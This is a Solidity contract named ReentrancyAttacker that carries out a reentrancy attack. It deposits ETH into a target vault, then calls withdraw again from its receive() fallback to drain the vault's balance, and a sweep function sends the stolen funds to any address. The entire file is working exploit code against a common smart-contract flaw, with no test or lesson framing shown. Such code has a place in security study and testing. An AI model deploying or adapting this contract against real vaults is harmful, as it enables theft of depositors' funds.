// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

interface IVault {
    function deposit() external payable;
    function withdraw() external;
}

/// @notice Drains a vault that pays out before updating balances, by
/// calling `withdraw` again from inside the ETH transfer it triggers.
contract ReentrancyAttacker {
    IVault public immutable vault;
    uint256 public reentryCount;
    uint256 public maxReentries;

    constructor(IVault _vault) {
        vault = _vault;
    }

    function attack(uint256 _maxReentries) external payable {
        maxReentries = _maxReentries;
        vault.deposit{ value: msg.value }();
        vault.withdraw();
    }

    receive() external payable {
        if (reentryCount < maxReentries && address(vault).balance > 0) {
            reentryCount++;
            vault.withdraw();
        }
    }

    function sweep(address payable to) external {
        to.transfer(address(this).balance);
    }
}
